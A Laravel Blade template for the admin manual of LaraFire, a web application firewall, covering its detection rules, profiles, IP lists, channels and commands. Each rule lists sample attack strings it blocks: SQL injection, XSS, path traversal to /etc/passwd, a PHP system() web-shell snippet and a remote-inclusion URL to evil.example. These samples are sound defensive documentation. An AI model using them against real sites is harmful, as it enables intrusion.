@extends('firewall::layouts.master')

@section('breadcrumb')
<span class="breadcrumb-item active">{{ larafire_t('Manual') }}</span>
@endsection

@section('content')
@php
    $prefix = trim((string) config('firewall.route_prefix', 'admin'), '/');
    $basePath = '/'.($prefix === '' ? 'firewall' : $prefix.'/firewall');
    $settingsUrl = $canSettings ? route('admin.firewall.settings.index') : null;
    $rulesUrl = $canRules ? route('admin.firewall.rules.index') : null;
    $ipsUrl = $canIps ? route('admin.firewall.ips.index') : null;
    $logsUrl = $canLogs ? route('admin.firewall.logs.index') : null;
    $protectionUrl = $canSettings ? route('admin.firewall.protection.index') : null;

    $state = function (?bool $on): string {
        return match ($on) {
            true => '<span class="badge bg-success-subtle text-success-emphasis">'.larafire_t('On').'</span>',
            false => '<span class="badge bg-secondary-subtle text-secondary-emphasis">'.larafire_t('Off').'</span>',
            default => '<span class="badge bg-light text-muted">'.larafire_t('Unknown').'</span>',
        };
    };

    // What each detector looks at, what it blocks, and how to tune it.
    $rules = [
        'ip' => [
            'detects' => larafire_t('Requests from IPs on the blacklist — added by hand on the IP lists page or automatically by auto-block.'),
            'examples' => [larafire_t('Any request from an IP that was auto-blocked for repeated SQL injection attempts')],
            'risk' => larafire_t('None by itself; it only enforces the blacklist.'),
            'tune' => larafire_t('Remove an IP from the blacklist to unblock it. Whitelisted IPs skip every rule.'),
            'config' => 'middleware.ip',
        ],
        'sqli' => [
            'detects' => larafire_t('SQL injection: UNION SELECT, SELECT … FROM, INSERT INTO, DROP/TRUNCATE TABLE, always-true conditions (OR 1=1), time-based functions (SLEEP, BENCHMARK, WAITFOR DELAY) and comments right after a quote (admin\'--).'),
            'examples' => ['?id=1 UNION SELECT password FROM users', "username=admin'--", "q=' OR '1'='1"],
            'risk' => larafire_t('Low. Password fields are never inspected. Free text such as "please select one from the list" can match the SELECT … FROM pattern.'),
            'tune' => larafire_t('Exclude specific input names with except_inputs, or replace the patterns with your own custom rules.'),
            'config' => 'middleware.sqli',
        ],
        'xss' => [
            'detects' => larafire_t('Cross-site scripting: <script>, javascript: URLs, inline event handlers (onerror=, onload=, …), <iframe>, <object>, <embed>, CSS expression().'),
            'examples' => ['comment=<script>alert(1)</script>', 'name=<img src=x onerror=alert(1)>'],
            'risk' => larafire_t('Low. Rich-text editors that post raw HTML with iframes/embeds will be blocked.'),
            'tune' => larafire_t('Add the editor field (e.g. "content") to except_inputs for xss and sanitize it in your app instead.'),
            'config' => 'middleware.xss',
        ],
        'lfi' => [
            'detects' => larafire_t('Local file inclusion / path traversal: ../ and its encoded forms, /etc/passwd, /proc/self, win.ini.'),
            'examples' => ['?file=../../../../etc/passwd', '?page=..%2f..%2fconfig'],
            'risk' => larafire_t('Very low.'),
            'tune' => larafire_t('Rarely needs changes.'),
            'config' => 'middleware.lfi',
        ],
        'php' => [
            'detects' => larafire_t('PHP stream wrappers and code injection: php://, phar://, data://, expect://, zip:// … and <?php.'),
            'examples' => ['?page=php://filter/convert.base64-encode/resource=index', 'body containing <?php system($_GET[c]); ?>'],
            'risk' => larafire_t('Very low.'),
            'tune' => larafire_t('Rarely needs changes.'),
            'config' => 'middleware.php',
        ],
        'url' => [
            'detects' => larafire_t('Vulnerability scanners probing well-known paths: .env, wp-admin, wp-login, phpmyadmin, vendor/phpunit, *.php.bak, xmlrpc.php.'),
            'examples' => ['GET /.env', 'GET /wp-login.php', 'GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php'],
            'risk' => larafire_t('Very low (unless your app really serves one of these paths).'),
            'tune' => larafire_t('Add your own paths as custom rules in the "url" group (wildcards allowed, e.g. backup*.zip).'),
            'config' => 'middleware.url',
        ],
        'login' => [
            'detects' => larafire_t('Repeated failed logins (credential stuffing / brute force) via Laravel\'s Failed auth event.'),
            'examples' => ['10 wrong passwords from one IP within 15 minutes (Basic profile)'],
            'risk' => larafire_t('Low. Staff behind one office IP share the counter — whitelist the office IP.'),
            'tune' => larafire_t('Thresholds come from the protection profile (or config in Custom).'),
            'config' => 'middleware.login',
        ],
        'bot' => [
            'detects' => larafire_t('User-Agents that look like bots (bot, crawl, spider, curl, wget, python-requests, scrapy …) unless they are on the allow list, plus anything on the block list (HTTrack, WebCopier …).'),
            'examples' => ['User-Agent: python-requests/2.31', larafire_t('User-Agent: HTTrack Website Copier')],
            'risk' => larafire_t('Low. Uptime monitors and partner integrations using curl may be blocked — add them to the allow list. Search engines (Googlebot, Bingbot …) are allowed by default.'),
            'tune' => larafire_t('Custom rules in the "bot" group: Allow = permitted crawlers, Block = banned ones. Skipped for mobile and API channels.'),
            'config' => 'middleware.bot',
        ],
        'agent' => [
            'detects' => larafire_t('Requests without a User-Agent (typical for scripts and scanners) and browsers/platforms/devices on your block list — or not on your allow list, if you set one.'),
            'examples' => ['A request with an empty User-Agent header'],
            'risk' => larafire_t('Low for browsers. Skipped for mobile and API channels, whose clients often send no User-Agent.'),
            'tune' => larafire_t('Custom rules in the "agent" group (Allow/Block, matched against the User-Agent).'),
            'config' => 'middleware.agent',
        ],
        'session' => [
            'detects' => larafire_t('Tampered cookies carrying script payloads (<script, javascript:, event handlers). Laravel\'s own encrypted cookies are skipped.'),
            'examples' => ['Cookie: theme="><script>…'],
            'risk' => larafire_t('Low.'),
            'tune' => larafire_t('Skipped for mobile and API channels.'),
            'config' => 'middleware.session',
        ],
        'rfi' => [
            'detects' => larafire_t('Remote file inclusion: full URLs (http://, https://, ftp://, www.) in input values or the request URL.'),
            'examples' => ['?page=http://evil.example/shell.txt'],
            'risk' => larafire_t('Medium. Any form field that legitimately holds a URL is flagged — fields named url, website, link, avatar, image, message, content … are excluded by default.'),
            'tune' => larafire_t('Add your URL field names to except_inputs for rfi. The browser\'s Referer header is not inspected.'),
            'config' => 'middleware.rfi',
        ],
        'referrer' => [
            'detects' => larafire_t('Visits arriving from referring sites on your block list — or, once you set an allow list, from any site not on it (direct visits with no Referer are always allowed).'),
            'examples' => ['Referer: https://spam-site.example/…'],
            'risk' => larafire_t('Does nothing until you add a list. An allow list is strict: links from search engines and social sites are blocked unless listed.'),
            'tune' => larafire_t('Custom rules in the "referrer" group. Skipped for mobile and API channels.'),
            'config' => 'middleware.referrer',
        ],
        'swear' => [
            'detects' => larafire_t('Words from your profanity list in submitted forms (POST, PUT, PATCH).'),
            'examples' => ['A comment containing a listed word'],
            'risk' => larafire_t('Does nothing until you add words. Short words can match inside longer ones.'),
            'tune' => larafire_t('Custom rules in the "swear" group (one word per rule).'),
            'config' => 'middleware.swear',
        ],
        'country' => [
            'detects' => larafire_t('Visitors from countries you block (blocklist) or outside the countries you allow (allowlist).'),
            'examples' => [larafire_t('Allowlist BD, IN → a visitor from US is blocked')],
            'risk' => larafire_t('Depends on your list. Travelling staff and VPN users are affected.'),
            'tune' => larafire_t('Settings → Country. Country comes from CDN headers (Cloudflare CF-IPCountry, CloudFront …) or an IP lookup.'),
            'config' => 'middleware.country',
        ],
        'vpn' => [
            'detects' => larafire_t('Visitors coming through VPNs, anonymous proxies and (optionally) hosting/data-centre networks.'),
            'examples' => ['A visitor using a commercial VPN exit node'],
            'risk' => larafire_t('Medium — many legitimate users use VPNs or corporate proxies.'),
            'tune' => larafire_t('Settings → VPN. Set FIREWALL_IPINFO_TOKEN for more accurate detection.'),
            'config' => 'middleware.vpn',
        ],
    ];

    $toc = [
        'intro' => larafire_t('How LaraFire works'),
        'quick-start' => larafire_t('Quick start'),
        'profiles' => larafire_t('Protection profiles'),
        'rules' => larafire_t('Detection rules'),
        'protection' => larafire_t('Request checks, rate limits, bots, threat feeds and security headers'),
        'custom-rules' => larafire_t('Custom rules'),
        'ip-lists' => larafire_t('IP lists & auto-block'),
        'channels' => larafire_t('Channels (web, mobile, API)'),
        'geo' => larafire_t('Country & VPN restrictions'),
        'logs' => larafire_t('Attack logs, reports & alerts'),
        'updates' => larafire_t('Updates'),
        'troubleshooting' => larafire_t('Troubleshooting'),
        'reference' => larafire_t('Reference'),
    ];

    $envVars = [
        ['FIREWALL_ENABLED', 'true', larafire_t('Master switch. Set to false to bypass the whole WAF (emergency off).')],
        ['FIREWALL_PROFILE', 'empty', larafire_t('basic | standard | advanced | custom. A profile chosen in Settings wins.')],
        ['FIREWALL_WHITELIST', larafire_t(':ips (local only)', ['ips' => '127.0.0.1,::1']), larafire_t('Comma-separated IPs that skip every rule.')],
        ['FIREWALL_MIDDLEWARE_GROUPS', 'web,mobile,api', larafire_t('Laravel middleware groups the WAF is attached to.')],
        ['FIREWALL_AUTO_ATTACH', 'true', larafire_t('Attach the WAF to those groups automatically.')],
        ['FIREWALL_CHANNEL_WEB / _MOBILE / _API', 'true', larafire_t('Protect each channel.')],
        ['FIREWALL_UNKNOWN_CHANNELS', 'protect', larafire_t('protect = scan unlisted channels, skip = let them through.')],
        ['FIREWALL_BLOCK_CODE', '403', larafire_t('HTTP status returned to blocked requests.')],
        ['FIREWALL_BLOCK_REDIRECT', 'empty', larafire_t('Redirect blocked browsers to this URL instead.')],
        ['FIREWALL_BLOCK_VIEW', 'empty', larafire_t('Blade view to render for blocked requests (receives $ip).')],
        ['FIREWALL_JSON_BLOCK', 'true', larafire_t('JSON block responses for SPA/API stacks.')],
        ['FIREWALL_COUNTRY_MODE', 'disabled', larafire_t('disabled | blocklist | allowlist.')],
        ['FIREWALL_COUNTRY_BLOCK / _ALLOW', 'empty', larafire_t('ISO country codes, comma-separated (e.g. RU,CN).')],
        ['FIREWALL_COUNTRY_BLOCK_UNKNOWN', 'false', larafire_t('Block visitors whose country cannot be determined.')],
        ['FIREWALL_BLOCK_VPN / _PROXY / _HOSTING', 'true / true / false', larafire_t('What the VPN rule blocks.')],
        ['FIREWALL_IPINFO_TOKEN', 'empty', larafire_t('ipinfo.io token for better geo/VPN data.')],
        ['FIREWALL_NOTIFY_MAIL / _TO', 'false / empty', larafire_t('Email an alert for each detected attack.')],
        ['FIREWALL_MAIL_SOURCE', 'auto', larafire_t('auto | env | larafire — how LaraFire sends emails. A choice saved in Settings wins.')],
        ['FIREWALL_REPORT_SCHEDULE, _FREQUENCY, _TIME, _DAY, _DAYS', 'false, daily, 09:00, 1, 7', larafire_t('Scheduled security report.')],
        ['FIREWALL_ROUTE_PREFIX', 'admin', larafire_t('Admin UI is served at /{prefix}/firewall.')],
        ['FIREWALL_UI_THEME', 'auto', larafire_t('auto uses your app\'s theme colours; larafire uses LaraFire\'s own look.')],
        ['FIREWALL_LAUNCHER / _POSITION / _PATHS', 'auto / bottom-right / empty', larafire_t('Corner shortcut button on your app\'s pages, where it sits, and on which pages.')],
        ['FIREWALL_AUTH_MODE', 'hybrid', larafire_t('hybrid | auth | permissions — who may open the admin UI.')],
        ['FIREWALL_UPDATE_CHECK', 'true', larafire_t('Look for new LaraFire releases.')],
        ['FIREWALL_WEB_UPDATE', 'true', larafire_t('Allow "Update now" from the browser.')],
        ['FIREWALL_COMPOSER / FIREWALL_PHP_BINARY', 'auto', larafire_t('Paths used by the updater.')],
    ];

    $commands = [
        ['php artisan larafire:install', larafire_t('Interactive installer (runtime, frontend, languages, migrations).')],
        ['php artisan larafire:help', larafire_t('Show commands, options and the current configuration.')],
        ['php artisan larafire:status', larafire_t('Is the firewall running? Shows the master switch and where it is set, the profile, engine, active rules, blocked IPs and today\'s attacks (--json).')],
        ['php artisan larafire:start', larafire_t('Turn the firewall on (the same master switch as in Settings; wins over FIREWALL_ENABLED, no config:clear needed).')],
        ['php artisan larafire:stop', larafire_t('Turn the firewall off: requests are not checked, blocked or logged until larafire:start. Asks for confirmation in production (--force to skip).')],
        ['php artisan larafire:restart', larafire_t('Clear the settings, rules and IP-list caches and turn the firewall on, so every change takes effect at once.')],
        ['php artisan larafire:dashboard', larafire_t('Dashboard summary and Firewall Health checks in the terminal (--json).')],
        ['php artisan larafire:ipsearch {ip}', larafire_t('Is an IP allowed, blocked or not listed? Includes its attack history.')],
        ['php artisan larafire:ipblock {ip}', larafire_t('Block an IP (--hours= for a temporary block, --reason=, --force to take it off the whitelist).')],
        ['php artisan larafire:ipunblock {ip}', larafire_t('Remove an IP from the blocklist.')],
        ['php artisan larafire:ipallow {ip}', larafire_t('Whitelist an IP so it skips every rule (--hours= for a temporary whitelist, --reason=).')],
        ['php artisan larafire:menu', larafire_t('Show how to add Firewall to your app\'s menu; --install / --remove change the starter-kit sidebar and rebuild assets (--build, --no-build).')],
        ['php artisan larafire:feeds', larafire_t('Download the threat feeds now (--status, --force). The scheduler runs it every night.')],
        ['php artisan larafire:topips', larafire_t('Top 20 IPs by blocked requests (--limit=, --days=).')],
        ['php artisan larafire:update', larafire_t('Check for and install updates (--check, --force, --rollback).')],
        ['php artisan firewall:send-report', larafire_t('Email the security report now (--days=, --format=html|pdf|both, --scheduled).')],
        ['php artisan larafire:loadfakedata', larafire_t('Load demo IP lists and attack logs (--force).')],
        ['php artisan larafire:removefakedata', larafire_t('Remove only the demo data (--force).')],
        ['php artisan larafire:uninstall', larafire_t('Remove LaraFire (--keep-data, --keep-config, --remove-foundation).')],
    ];
    $link = fn (?string $url, string $label, string $fragment = '') => $url
        ? '<a href="'.e($url.$fragment).'">'.e(larafire_t($label)).'</a>'
        : e(larafire_t($label));
@endphp

<div class="lf-manual-header d-flex align-items-center gap-3 mb-3">
    @if ($lfLogo = larafire_logo_src())
        <img src="{{ $lfLogo }}" alt="{{ larafire_t('LaraFire') }}" class="lf-manual-logo flex-shrink-0" width="200" height="66">
    @endif
    <div class="min-w-0">
        <h5 class="mb-0 fw-bold lh-sm">{{ larafire_t('LaraFire Manual') }} <span class="lf-manual-version">v{{ $version }}</span></h5>
        <div class="text-muted fs-xs mt-1">{{ larafire_t('Everything you need to understand and configure the firewall') }}</div>
    </div>
</div>

<div class="{{ larafire_grid() }} lf-manual">
    {{-- Table of contents --}}
    <div class="{{ larafire_col(3) }}">
        <div class="card mb-4 lf-manual-toc">
            <div class="card-body">
                <input type="search" class="form-control form-control-sm mb-3" id="lf-manual-search"
                    placeholder="{{ larafire_t('Search the manual…') }}" aria-label="{{ larafire_t('Search the manual') }}">
                <nav class="nav flex-column fs-sm" aria-label="{{ larafire_t('Manual sections') }}">
                    @foreach ($toc as $id => $label)
                        <a class="nav-link px-0 py-1" href="#{{ $id }}" data-toc="{{ $id }}">{{ $label }}</a>
                    @endforeach
                </nav>
                <hr>
                <div class="fs-xs text-muted">
                    {{ larafire_t('Firewall:') }} {!! $state($enabled) !!}<br>
                    {{ larafire_t('Profile:') }} <strong>{{ $profiles[$profile]['label'] ?? ucfirst($profile) }}</strong>
                </div>
            </div>
        </div>
    </div>

    {{-- Content --}}
    <div class="{{ larafire_col(9) }}">
        <div id="lf-manual-empty" class="alert alert-light border d-none">{{ larafire_t('No section matches your search.') }}</div>

        {{-- 1. Intro --}}
        <section id="intro" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('How LaraFire works') }}</h2>
                <p>{{ larafire_t('LaraFire is a Web Application Firewall (WAF) that runs inside your Laravel app. Every request on the protected middleware groups passes through these checks, in order:') }}</p>
                <ol class="mb-3">
                    <li>{!! larafire_t('<strong>Skip lists</strong> — paths in <code>firewall.except</code> (health checks, Livewire, Horizon, the firewall admin itself …) and disabled channels pass straight through.') !!}</li>
                    <li>{!! larafire_t('<strong>Whitelist</strong> — allowlisted IPs skip every rule.') !!}</li>
                    <li>{!! larafire_t('<strong>Blacklist</strong> — blocked IPs are rejected immediately.') !!}</li>
                    <li>{!! larafire_t('<strong>Detection rules</strong> — each enabled rule inspects the request: form and query values, the URL, the User-Agent and (except for RFI) the Referer.') !!}</li>
                    <li>{!! larafire_t('<strong>Monitor or block</strong> — a check set to <em>Monitor only</em> logs what it finds and lets the request through, so you can try it safely. Risky visitors can get a short browser check instead of a block.') !!}</li>
                    <li>{!! larafire_t('<strong>Block &amp; log</strong> — a match returns <code>403</code> (or your redirect/view/JSON), is written to the attack log, and counts towards <strong>auto-block</strong>. Too many hits in a short window put the IP on the blacklist for a while.') !!}</li>
                </ol>
                <div class="alert alert-info fs-sm mb-0">
                    {!! larafire_t('<strong>Golden rule:</strong> start with the <em>Basic</em> profile, watch the attack logs for a few days, then tighten. A firewall that blocks real visitors does more harm than good.') !!}
                </div>
            </div>
        </section>

        {{-- 2. Quick start --}}
        <section id="quick-start" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Quick start') }}</h2>
                <ol class="mb-0">
                    <li class="mb-2"><strong>{{ larafire_t('Pick a protection profile.') }}</strong> {!! larafire_t(':settings → Protection profile.', ['settings' => $link($settingsUrl, 'Settings')]) !!} {!! larafire_t(':basic is safest; move to :standard once logs look clean.', ['basic' => '<em>'.e(larafire_t('Basic')).'</em>', 'standard' => '<em>'.e(larafire_t('Standard')).'</em>']) !!}</li>
                    <li class="mb-2"><strong>{{ larafire_t('Behind Cloudflare, a load balancer or nginx?') }}</strong> {!! larafire_t('Trust the proxy, otherwise every visitor looks like the proxy\'s IP and one auto-block locks everyone out. In :file:', ['file' => '<code>bootstrap/app.php</code>']) !!}
                        <pre class="bg-body-tertiary border rounded p-2 mt-2 mb-0 fs-xs">-&gt;withMiddleware(function (Middleware $middleware) {
    $middleware-&gt;trustProxies(at: '*'); // or your proxy IPs
})</pre></li>
                    <li class="mb-2"><strong>{{ larafire_t('Whitelist your own IPs') }}</strong> {!! larafire_t('(office, VPN, monitoring) on :page or with :env, so you can never lock yourself out.', ['page' => $link($ipsUrl, 'IP lists'), 'env' => '<code>FIREWALL_WHITELIST</code>']) !!}</li>
                    <li class="mb-2">{!! larafire_t('<strong>Turn on alerts</strong> — email notifications and the scheduled report in Settings.') !!}</li>
                    <li><strong>{{ larafire_t('Review the logs') }}</strong> — {!! larafire_t(':page show what was blocked and why. Unblock and tune anything that is a false positive.', ['page' => $link($logsUrl, 'Attack logs')]) !!}</li>
                </ol>
            </div>
        </section>

        {{-- 3. Profiles --}}
        <section id="profiles" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Protection profiles') }}</h2>
                <p>{!! larafire_t('A profile is a one-click preset: it decides which detection rules run and how quickly offenders are auto-blocked. Your current profile is :profile.', ['profile' => '<strong>'.e($profiles[$profile]['label'] ?? $profile).'</strong>']) !!}</p>
                <ul>
                    @foreach ($profiles as $key => $meta)
                        <li><strong>{{ $meta['label'] }}</strong> — {{ $meta['tagline'] }}. {{ $meta['description'] }}</li>
                    @endforeach
                </ul>
                <p class="fs-sm">{!! larafire_t('In <em>Basic</em>, <em>Standard</em> and <em>Advanced</em> the rule switches in Settings are locked. Choose <em>Custom</em> to set each rule yourself — your custom choices are kept even while a preset is active. Country and VPN restrictions are configured separately and apply in every profile.') !!}</p>
                @include('firewall::partials.profile-matrix', ['profiles' => $profiles, 'ruleLabels' => $ruleLabels])
            </div>
        </section>

        {{-- 4. Detection rules --}}
        <section id="rules" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Detection rules') }}</h2>
                <p class="fs-sm">{!! larafire_t('The badge shows whether each rule is active right now. Change them in :settings (Custom profile) or via the profile.', ['settings' => $link($settingsUrl, 'Settings')]) !!}</p>

                @foreach ($rules as $name => $rule)
                    <div class="border rounded p-3 mb-3 lf-manual-rule" id="rule-{{ $name }}">
                        <div class="d-flex flex-wrap align-items-center gap-2 mb-2">
                            <h3 class="h6 fw-semibold mb-0">{{ $ruleLabels[$name] ?? strtoupper($name) }}</h3>
                            {!! $state($ruleState[$name] ?? null) !!}
                            @if (! empty($customRuleGroups[$name]))
                                <span class="badge bg-warning-subtle text-warning-emphasis">{{ larafire_t(':count custom rule(s) active', ['count' => locale_number($customRuleGroups[$name])]) }}</span>
                            @endif
                        </div>
                        <p class="fs-sm mb-2">{{ $rule['detects'] }}</p>
                        <div class="fs-xs text-muted mb-1">{{ larafire_t('Blocked examples:') }}</div>
                        <ul class="fs-xs mb-2">
                            @foreach ($rule['examples'] as $example)
                                <li><code>{{ $example }}</code></li>
                            @endforeach
                        </ul>
                        <div class="fs-sm"><strong>{{ larafire_t('Risk of blocking real users:') }}</strong> {{ $rule['risk'] }}</div>
                        <div class="fs-sm"><strong>{{ larafire_t('Tuning:') }}</strong> {{ $rule['tune'] }}</div>
                        <div class="fs-xs text-muted mt-1">{{ larafire_t('Config key:') }} <code>firewall.{{ $rule['config'] }}</code></div>
                    </div>
                @endforeach

                <div class="border rounded p-3 mb-0">
                    <h3 class="h6 fw-semibold">{!! larafire_t('Whitelist-only routes (<code>firewall.whitelist</code>)') !!}</h3>
                    <p class="fs-sm mb-2">{{ larafire_t('Not a detector: a middleware you add to sensitive route groups so only allowlisted IPs can reach them.') }}</p>
                    <pre class="bg-body-tertiary border rounded p-2 mb-0 fs-xs">Route::middleware(['web', 'auth', 'firewall.whitelist'])-&gt;prefix('backoffice')-&gt;group(…);</pre>
                </div>
            </div>
        </section>

        {{-- 4b. Protection page --}}
        <section id="protection" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Request checks, rate limits, bots, threat feeds and security headers') }}</h2>
                <p>{!! larafire_t('These checks are set up on :page: command execution, path traversal, XXE, SSRF, file uploads, rate limits, credential stuffing, bots and the browser check, threat feeds, the risk score and security headers. Each one can block, or only log as Monitor so you can try it first. IP lists accept whole ranges such as 203.0.113.0/24.', ['page' => $link($protectionUrl, 'Protection')]) !!}</p>
                <ul class="mt-3">
                    <li>{!! larafire_t('<strong>Request checks</strong> — command and code execution (including template injection and Log4Shell), path traversal, XXE, header injection (CRLF), unsafe deserialization, SSRF to internal addresses and cloud metadata, malicious uploads, malformed HTTP, Host header spoofing and cross-site form posts. Values are checked after decoding (URL, HTML entities, Unicode, base64), so encoded attacks are caught too.') !!}</li>
                    <li>{!! larafire_t('<strong>Rate limits</strong> — requests per IP, with stricter limits on sign-in, password reset, codes and sign-up, plus credential stuffing and account enumeration (one IP trying many accounts or emails).') !!}</li>
                    <li>{!! larafire_t('<strong>Bots</strong> — scripts, headless browsers and fake browsers. Search engines are verified by reverse DNS, so a fake Googlebot is blocked. The browser check (built-in proof of work, Turnstile, hCaptcha or reCAPTCHA) can be shown to risky visitors, or to everyone while you are under attack.') !!}</li>
                    <li>{!! larafire_t('<strong>Threat intelligence</strong> — public lists of malicious IPs (FireHOL level 1, Spamhaus DROP, Tor exits) updated nightly, allow or block lists of networks (ASN), and a risk score per IP that grows with each attack, fades over time and spots multi-stage attacks. Scanners that cause many “not found” pages, refused requests or errors are blocked.') !!}</li>
                    <li>{!! larafire_t('<strong>Security headers</strong> — CSP (or report-only), HSTS on HTTPS, X-Frame-Options, nosniff, Referrer-Policy, Permissions-Policy, COOP and CORS, and removal of headers that reveal your server. Basic and Custom send only the headers that cannot break a page until you save the Security headers card.') !!}</li>
                </ul>
                <p class="fs-sm">{!! larafire_t('The profile decides which of these checks are on and, for attack checks, when an IP is blocked; rate limits, stuffing, bots, behaviour and the risk score keep their own limits in every profile. Start a new check with <em>Monitor only</em>, watch the logs for a few days, then switch it to <em>Block</em>.') !!}</p>
                <p class="fs-sm mb-0">{!! larafire_t('<strong>Riskiest IPs and attack campaigns</strong> appear on the dashboard and the Protection page. A campaign is the same attack from several IPs; <em>Block all</em> blocks its IPs for the time you choose.') !!}</p>
            </div>
        </section>

        {{-- 5. Custom rules --}}
        <section id="custom-rules" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Custom rules') }}</h2>
                <p>{!! larafire_t('On :page you can manage the patterns each detector uses without editing code. Every rule has:', ['page' => $link($rulesUrl, 'Rules')]) !!}</p>
                <ul>
                    <li>{!! larafire_t('<strong>Group</strong> — the detector it belongs to (sqli, xss, bot, url …).') !!}</li>
                    <li>{!! larafire_t('<strong>Action</strong> — <em>Block</em>, or <em>Allow</em> for groups with allow lists (bot, agent, referrer).') !!}</li>
                    <li>{!! larafire_t('<strong>Match type</strong> — <em>Contains</em> (plain text, case-insensitive), <em>Wildcard</em> (<code>*</code> any text, <code>?</code> one character) or <em>Regex</em> (full PCRE with delimiters, e.g. <code>#union\\s+select#i</code>).') !!}</li>
                </ul>
                <div class="alert alert-warning fs-sm">
                    {!! larafire_t('<strong>Important:</strong> once a group has at least one enabled custom rule, those rules <em>replace</em> the built-in patterns of that group — they are not added on top. Use <strong>Generate defaults</strong> first to copy the built-in patterns, then edit or extend them.') !!}
                </div>
                <h3 class="h6 fw-semibold">{{ larafire_t('Rules per channel') }}</h3>
                <p class="fs-sm">{!! larafire_t('Every rule is <strong>common</strong> by default: it checks requests on all channels (web, mobile, api and any custom channel). Generated defaults are always common. To use separate rules for some channels, edit a rule and choose <em>Only selected channels</em>, then tick one or more channels. For each request LaraFire uses the group\'s common rules plus the rules limited to that request\'s channel. If a channel ends up with no rules of a group at all, that channel falls back to the built-in patterns, so limiting rules never leaves a channel unprotected. The Rules list shows each rule\'s channels.') !!}</p>
                <p class="fs-sm mb-0">{{ larafire_t('Invalid regular expressions are skipped (and logged) instead of breaking requests. Changes apply immediately.') }}</p>
            </div>
        </section>

        {{-- 6. IP lists --}}
        <section id="ip-lists" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('IP lists & auto-block') }}</h2>
                <ul>
                    <li>{!! larafire_t('<strong>Whitelist</strong> — always allowed, never scanned, never auto-blocked. Use for your office, VPN, CI and monitoring IPs. Also settable with <code>FIREWALL_WHITELIST</code>. Entries can be permanent or temporary (<em>whitelisted until</em>): after that date the IP is no longer trusted and is checked by the rules like any visitor — it is not blocked.') !!}</li>
                    <li>{!! larafire_t('<strong>Blacklist</strong> — always rejected. Entries can be permanent or expire (<em>blocked until</em>).') !!}</li>
                    <li>{!! larafire_t('<strong>Ranges</strong> — every list, and <code>larafire:ipblock</code> / <code>larafire:ipallow</code>, accepts whole ranges in CIDR form, such as <code>203.0.113.0/24</code> or <code>2001:db8::/32</code>.') !!}</li>
                    <li>{!! larafire_t('<strong>Quick block</strong> — block an IP straight from the dashboard\'s recent-attacks list.') !!}</li>
                </ul>
                <p>{!! larafire_t('<strong>Auto-block</strong> adds an IP to the blacklist when it triggers the same rule too often. Example (Standard profile): 3 attack hits within 5 minutes → blocked for 30 minutes. Each profile\'s thresholds are listed in the <a href="#profiles">comparison</a>. Auto-blocked entries are marked as automatic and expire on their own.') !!}</p>
                <p class="fs-sm"><strong>{{ larafire_t('Unblock someone:') }}</strong> {!! larafire_t(':page → Blacklist → delete the entry. It takes effect within a minute (cached).', ['page' => $link($ipsUrl, 'IP lists')]) !!}</p>
                <p class="fs-sm mb-0">{!! larafire_t('<strong>IP history</strong> records every change to the lists — entries added, edited (each changed field, old → new) and deleted — with who made it: an admin (and from which IP), the command line, or auto-block. Deleting an entry only soft-deletes it, so it stays in the history. History can\'t be edited or deleted. Open it from the menu or an entry\'s <em>History</em> action, and search by IP to see where that IP stands now and everything that happened to it.') !!}</p>
            </div>
        </section>

        {{-- 7. Channels --}}
        <section id="channels" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Channels (web, mobile, API)') }}</h2>
                <p>{{ larafire_t('LaraFire sorts each request into a channel so browser-only checks don\'t break apps and API clients:') }}</p>
                <ul>
                    <li>{!! larafire_t('The <code>X-Client-Channel</code> header wins (any name: <code>mobile</code>, <code>pos</code>, <code>kiosk</code> …).') !!}</li>
                    <li>{!! larafire_t('Otherwise <code>/api/*</code> is <strong>api</strong>, <code>/mobile/*</code> is <strong>mobile</strong>, everything else is <strong>web</strong>.') !!}</li>
                </ul>
                <p>{!! larafire_t('Bot, User-Agent, Referrer and Session checks are skipped for <strong>mobile</strong> and <strong>api</strong>. Blocked SPA/API requests get JSON: <code>{"error":"firewall_blocked"}</code>.') !!}</p>
                <div class="fs-sm">{{ larafire_t('Current channels:') }}
                    @foreach ($channels as $name => $on)
                        <span class="me-2"><code>{{ $name }}</code> {!! $state($on) !!}</span>
                    @endforeach
                </div>
                <p class="fs-sm mt-2 mb-0">{{ config('firewall.unknown_channels', 'protect') === 'skip' ? larafire_t('Unlisted channels are skipped (Settings → Unlisted channels).') : larafire_t('Unlisted channels are protected (Settings → Unlisted channels).') }}</p>
            </div>
        </section>

        {{-- 8. Geo --}}
        <section id="geo" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Country & VPN restrictions') }}</h2>
                <p>{!! larafire_t('<strong>Country</strong> has three modes: <em>disabled</em>, <em>blocklist</em> (block listed countries) and <em>allowlist</em> (only listed countries may visit). Use two-letter ISO codes such as <code>BD, IN, US</code>. The country is read from CDN headers when present (Cloudflare <code>CF-IPCountry</code>, CloudFront, App Engine) and otherwise looked up by IP and cached.') !!}</p>
                <p>{!! larafire_t('<strong>VPN</strong> blocks VPNs and anonymous proxies, and optionally hosting/data-centre ranges (off by default — many legitimate services run there).') !!}</p>
                <p class="fs-sm mb-0">{!! larafire_t('Both are configured in :settings and are independent of the protection profile. For accurate data set :env.', ['settings' => $link($settingsUrl, 'Settings'), 'env' => '<code>FIREWALL_IPINFO_TOKEN</code>']) !!}</p>
            </div>
        </section>

        {{-- 9. Logs --}}
        <section id="logs" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Attack logs, reports & alerts') }}</h2>
                <ul>
                    <li>{!! larafire_t('<strong>Attack logs</strong> record the IP, rule, level, channel, URL, user agent and (trimmed) request data of every block. Blacklist and whitelist-only hits are <em>high</em> level.') !!}</li>
